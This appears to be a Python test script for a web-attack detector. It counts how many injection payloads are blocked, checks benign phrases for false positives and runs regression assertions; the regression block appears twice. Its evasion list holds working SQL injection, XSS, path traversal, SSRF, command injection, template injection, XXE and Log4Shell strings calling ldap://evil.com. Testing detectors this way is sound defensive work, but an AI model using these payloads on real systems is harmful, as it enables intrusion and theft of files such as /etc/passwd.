exec(''.join(open('test_suite_100.py').readlines()[:21]))
from attack_library import detect_attack
missed=[p for p in payloads if not detect_attack(p)['blocked']]
benign=['how to delete a file in python','x=5 and y=10 in math','best internal medicine doctor','curl my hair tutorial']
benign+=['How do I select a union representative?', 'The script for the play is ready', 'Please update my profile picture', 'The constructor built a prototype house', 'cat photos are the best', 'Price $100 for a 7*7 inch frame', 'Email me at admin@example.com about the order', 'The meeting is at 127.0.0.1 cafe, table 5', 'my router is 192.168.1.1 at home', 'version 127.5 released', 'code /* note */ here', 'hello {{name}}', 'I love java and javascript programming', '1=1 is true in mathematics', 'photo.jpg and document.pdf are attached', 'discount 100% until friday']
fp=[b for b in benign if detect_attack(b)['blocked']]
print(f"payloads blocked: {len(payloads)-len(missed)}/{len(payloads)}")
print("missed:",missed)
print("false positives:",fp)

evasion=["1/**/OR/**/1=1","1%2520OR%25201=1","' oR '1'='1","<ScRiPt>alert(1)</ScRiPt>","....//....//etc/passwd","1;SeLeCt password","data:text/html;base64,[STRIPPED]","http://2130706433/admin","http://0x7f000001/admin","http://0177.0.0.1/admin","http://127.1/admin","cat${IFS}/etc/passwd",";cat</etc/passwd"]
evasion+=["<svg onload=alert(1)>","<body onload=alert(1)>","<details open ontoggle=alert(1)>","1 AND extractvalue(1,concat(0x7e,version()))",'admin" OR "1"="1',"{{7*7}}","${7*7}","<%= 7*7 %>","${jndi:ldap://evil.com/a}","${${lower:j}ndi:ldap://evil.com/a}","admin)(|(password=*))",'{"__proto__":{"admin":true}}',"test%0d%0aSet-Cookie:%20x=y","shell.php.jpg","shell.phtml","C:\\windows\\system32\\drivers\\etc\\hosts","%u2215etc%u2215passwd","UN/**/ION/**/SEL/**/ECT","%252e%252e%252fetc%252fpasswd","java%0ascript:alert(1)"]
evasion+=["' union(select password from users)--", "' having 1=1--", '#{7*7}', "{{7*'7'}}", "' or count(/*)=1 or '", '<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>', "' union all select password--", '<math><mi//xlink:href="data:x,<script>alert(4)</script>">', '{"$gt":""}', '{"$where":"sleep(1000)"}']
missed_ev=[e for e in evasion if not detect_attack(e)['blocked']]
print(f"evasion blocked: {len(evasion)-len(missed_ev)}/{len(evasion)}")
print("missed evasion:",missed_ev)

# --- review regression tests ---
_pad='a '*2000
assert detect_attack(_pad+"or 'x'='x'")['blocked']
assert detect_attack(_pad+'http://localhost/admin')['blocked']
assert not detect_attack(_pad+'hello world this is fine')['blocked']
assert detect_attack('\uff1cscript\uff1ealert(1)')['blocked']
assert detect_attack('&lt;svg onload=alert(1)&gt;')['blocked']
assert detect_attack('uni\u200bon sel\u200bect password')['blocked']
assert not detect_attack('caf\u00e9 menu &amp; prices')['blocked']
assert [detect_attack(e)['blocked'] for e in ['',None,123]]==[False,False,False]
print('review regression tests passed')

# --- review regression tests ---
_pad='a '*2000
assert detect_attack(_pad+"or 'x'='x'")['blocked']
assert detect_attack(_pad+'http://localhost/admin')['blocked']
assert not detect_attack(_pad+'hello world this is fine')['blocked']
assert detect_attack('\uff1cscript\uff1ealert(1)')['blocked']
assert detect_attack('&lt;svg onload=alert(1)&gt;')['blocked']
assert detect_attack('uni\u200bon sel\u200bect password')['blocked']
assert not detect_attack('caf\u00e9 menu &amp; prices')['blocked']
assert [detect_attack(e)['blocked'] for e in ['',None,123]]==[False,False,False]
print('review regression tests passed')
